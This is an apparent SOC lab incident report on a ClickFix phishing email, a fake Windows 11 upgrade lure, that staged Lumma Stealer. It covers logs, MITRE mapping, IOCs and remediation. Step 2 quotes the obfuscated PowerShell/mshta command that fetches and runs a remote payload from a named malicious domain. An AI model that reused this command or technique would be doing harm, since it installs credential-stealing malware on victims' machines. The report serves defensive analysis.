

INCIDENT INVESTIGATION REPORT: CASE 004 — CLICKFIX PHISHING & LUMMA STEALER

1. INCIDENT SUMMARY (5W FRAMEWORK)

---

* Alert Name: SOC338 - Lumma Stealer - DLL Side-Loading via Click Fix Phishing (EventID: 316)
* Alert Timestamp: 2025-03-13 09:44:00 (+03:00) / 06:44:00 UTC
* Who (Target & Context): Dylan (dylan@letsdefend.io), Endpoint Dylan (172.16.17.216), Account EC2AMAZ-ILGVOIN\LetsDefend
* What (Attack Vector): Spoofed Windows 11 Pro upgrade phishing email delivering a ClickFix fake verification script that executed obfuscated PowerShell + mshta.exe to stage Lumma Stealer
* Where (Infrastructure): SMTP/Phishing Host: 132.232.40.201 (windows-update[.]site); Payload/C2 Host: 172.67.139.19 (overcoatpassably[.]shop)
* Why (Objective): Credential harvesting, browser session/cookie theft, and cryptocurrency wallet exfiltration via Lumma Stealer
* Final Verdict: True Positive (Host 172.16.17.216 compromised and contained)

2. EMAIL & PHISHING LURE ANALYSIS

---

Inspection of Email Security and Exchange logs confirmed the malicious message bypassed perimeter blocking (Device Action: Allowed):

* SMTP Source IP: 132.232.40.201 (Source Port 23542 -> Exchange 172.16.20.3:25)
* From / Sender: update@windows-update.site
* To / Recipient: dylan@letsdefend.io
* Subject: Upgrade your system to Windows 11 Pro for FREE
* Embedded CTA URL: hxxps://www.windows-update[.]site/ (UPDATE NOW button)
* Social Engineering Tactic: Spoofed Microsoft Windows 11 branding with a fake countdown timer (4 Day 23 Hours 59 Mins) and ClickFix instructions (Win + R -> Ctrl + V -> Enter) disguised as a reCAPTCHA / update verification step

3. ENDPOINT & PROCESS EXECUTION FORENSICS (172.16.17.216)

---

Analysis of Endpoint Security (Browser History, Terminal History, and Processes) on workstation Dylan (172.16.17.216) reconstructed the complete execution chain:

Step 1 — Browser Visit (23:26:08):
chrome.exe (PID 5188) navigated to hxxps://www.windows-update[.]site/ directly from LetsDefend webmail (Referrer: [https://mail.letsdefend.io/](https://mail.letsdefend.io/)).

Step 2 — ClickFix Clipboard Execution (23:26:19 - 23:26:32):
The victim copied the malicious verification command from the webpage and executed it via the Windows Run dialog (explorer.exe -> powershell.exe PID 624 and child powershell.exe PID 7308):
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -w 1 powershell -Command ('ms]]]]]ht]]]]a]]].]]]exe [https://overcoatpassably.shop/Z8UZbPyVpGfdRS/maloy.mp4](https://overcoatpassably.shop/Z8UZbPyVpGfdRS/maloy.mp4)' -replace ']','') # "I am not a robot - reCAPTCHA Verification ID: 3824"

Step 3 — LOLBin Remote HTA Execution (23:26:20):
De-obfuscating the "]" characters resolved to mshta.exe (PID 7284, C:\Windows\System32\mshta.exe), spawned by powershell.exe to fetch and execute the remote payload hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4.

4. NETWORK & THREAT INTELLIGENCE CORRELATION

---

Correlating Proxy, Firewall, VirusTotal, and LetsDefend Threat Intel confirmed external C2 communication:

* Proxy Log: 172.16.17.216:27672 -> 132.232.40.201:443 | HTTP 200 OK GET hxxps://www.windows-update[.]site/ (chrome.exe)
* Firewall Log: 172.16.17.216:34211 -> 172.67.139.19:443 | Allowed GET hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4 (mshta.exe PID 7284)
* VirusTotal (Landing URL): hxxps://www.windows-update[.]site/ flagged malicious/phishing by 11/97 vendors (BitDefender, Kaspersky, Fortinet, Sophos, ESET)
* VirusTotal (Payload URL): hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4 flagged malicious by 14/92 vendors (Sophos, Webroot, alphaMountain.ai, Forcepoint ThreatSeeker)
* LetsDefend Threat Intel: overcoatpassably[.]shop explicitly tagged as LUMMA Stealer

5. MITRE ATT&CK MAPPING

---

* Initial Access | T1566.002 | Phishing: Spearphishing Link — Email from update@windows-update.site containing link to windows-update[.]site
* Execution | T1204.001 | User Execution: Malicious Link — Dylan clicked the phishing link from webmail (Referrer: [https://mail.letsdefend.io/](https://mail.letsdefend.io/))
* Execution | T1204 | User Execution (ClickFix) — Victim pasted and ran the fake reCAPTCHA verification string via Win + R
* Execution | T1059.001 | Command and Scripting Interpreter: PowerShell — Hidden PowerShell (-w 1) used -replace ']','' to de-obfuscate mshta.exe command
* Defense Evasion | T1027 | Obfuscated Files or Information — Bracket character insertion (ms]]]]]ht]]]]a]]].]]]exe) to evade static string detection
* Defense Evasion | T1218.005 | System Binary Proxy Execution: Mshta — C:\Windows\System32\mshta.exe (PID 7284) executed remote HTA payload disguised as .mp4
* Defense Evasion | T1574.002 | Hijack Execution Flow: DLL Side-Loading — Campaign stage mechanism associated with Lumma Stealer loader execution
* Command & Control | T1105 | Ingress Tool Transfer — Remote payload retrieval from hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4

6. INDICATORS OF COMPROMISE (IOCs)

---

* Email Address: update@windows-update[.]site (Spoofed phishing sender address)
* IPv4 Address: 132.232.40[.]201 (SMTP mail relay and phishing web server IP)
* Domain: windows-update[.]site (Phishing landing page hosting ClickFix script)
* URL: hxxps://www.windows-update[.]site/ (Initial lure URL clicked by victim)
* Domain: overcoatpassably[.]shop (Lumma Stealer payload staging / C2 domain)
* IPv4 Address: 172.67.139[.]19 (Resolved IP for overcoatpassably[.]shop)
* URL: hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4 (Remote malicious HTA payload fetched by mshta.exe)

7. CONTAINMENT, ERADICATION & REMEDIATION

---

Immediate Actions Completed:

* Host Isolation: Enabled network containment on workstation Dylan (172.16.17.216) via EDR to block ongoing C2 exfiltration.
* Mailbox Purge: Deleted the malicious phishing email from dylan@letsdefend.io's inbox via Email Security.

Recommended Follow-Up & Hardening:

1. Identity & Session Revocation (High Priority): Because Lumma Stealer harvests saved browser credentials, MFA session cookies, and API tokens, immediately force a password reset for Dylan, revoke all active SSO/OAuth sessions, and re-enroll MFA tokens.
2. Endpoint Re-imaging: Re-image workstation 172.16.17.216 rather than relying solely on file cleanup, ensuring no persistent Lumma Stealer or side-loaded DLL artifacts remain.
3. Perimeter & Mail Gateway Controls: Block windows-update[.]site, 132.232.40[.]201, overcoatpassably[.]shop, and 172.67.139[.]19 across Secure Email Gateway (SEG), web proxy, and perimeter firewalls, and enforce strict SPF, DKIM, and DMARC (p=reject) validation on inbound external domains.
4. Endpoint Detection Engineering: Alert on explorer.exe spawning powershell.exe or mshta.exe with obfuscated string replacement (-replace) or remote HTTP/HTTPS URL arguments (T1218.005), and restrict mshta.exe execution via AppLocker / Windows Defender Application Control (WDAC).
